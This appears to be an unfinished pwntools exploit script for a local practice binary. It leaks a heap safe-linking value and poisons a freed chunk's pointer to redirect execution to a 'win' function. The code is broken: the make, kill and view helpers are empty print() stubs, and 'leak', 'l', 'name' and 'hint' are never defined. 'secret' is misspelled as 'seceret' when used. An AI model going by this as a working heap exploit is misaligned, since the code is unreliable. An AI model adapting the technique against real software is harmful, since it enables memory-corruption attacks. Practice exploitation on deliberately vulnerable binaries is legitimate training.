from pwn import *
local = './prac'

p = process(local)

def make(id, name):
	print()

def kill(id):
	print()

def view(id):
	print()

make(0, b'lol')
make(1, b'poo')

kill(1)
kill(0)

# gdb.attach(p)

view(1)
p.recvuntil(b'Name: ')
secret = u64(p.recvline().strip().ljust(8, b'\x00'))
print(secret)

view(0)
p.recvuntil(b'Name: ')
safeleak = u64(p.recvline().strip().ljust(8, b'\x00'))
print(safeleak)


target = leak - 16
name(0, p64(target ^ seceret))

make(2, b'peepeepoopoo')
payload = p64(l.symbols['win'])
payload += p64(0x21)
make(3, payload)
hint(2) # or 0


# vis_heaps_
